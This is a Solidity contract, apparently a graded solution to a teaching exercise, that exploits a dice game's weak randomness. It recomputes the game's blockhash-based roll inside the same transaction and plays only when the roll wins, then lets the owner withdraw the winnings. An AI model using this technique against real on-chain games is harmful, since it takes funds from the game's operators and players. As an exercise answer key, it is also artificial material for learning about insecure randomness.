pragma solidity >=0.8.0 <0.9.0; //Do not change the solidity version as it negatively impacts submission grading
//SPDX-License-Identifier: MIT

import "./DiceGame.sol";
import "@openzeppelin/contracts/access/Ownable.sol";

contract RiggedRoll is Ownable {
    /////////////////
    /// Errors //////
    /////////////////

    error NotEnoughETH(uint256 required, uint256 available);
    error NotWinningRoll(uint256 roll);
    error InsufficientBalance(uint256 requested, uint256 available);

    //////////////////////
    /// State Variables //
    //////////////////////

    uint256 public constant ROLL_COST = 0.002 ether;

    DiceGame public diceGame;

    ///////////////////
    /// Constructor ///
    ///////////////////

    constructor(address payable diceGameAddress) Ownable(msg.sender) {
        diceGame = DiceGame(diceGameAddress);
    }

    ///////////////////
    /// Functions /////
    ///////////////////

    /// @notice Predicts the next DiceGame roll and only plays when it is a winner.
    function riggedRoll() external {
        uint256 available = address(this).balance;
        if (available < ROLL_COST) revert NotEnoughETH(ROLL_COST, available);

        // Same inputs, same block, same transaction => same "random" number as DiceGame.
        bytes32 prevHash = blockhash(block.number - 1);
        bytes32 hash = keccak256(abi.encodePacked(prevHash, address(diceGame), diceGame.nonce()));
        uint256 roll = uint256(hash) % 16;

        if (roll > 5) revert NotWinningRoll(roll);

        diceGame.rollTheDice{ value: ROLL_COST }();
    }

    /// @notice Sends `_amount` wei held by this contract to `_addr`.
    function withdraw(address _addr, uint256 _amount) external onlyOwner {
        uint256 available = address(this).balance;
        if (_amount > available) revert InsufficientBalance(_amount, available);

        (bool sent, ) = _addr.call{ value: _amount }("");
        require(sent, "Failed to send Ether");
    }

    /// @notice Accepts prizes from DiceGame and direct funding.
    receive() external payable {}
}
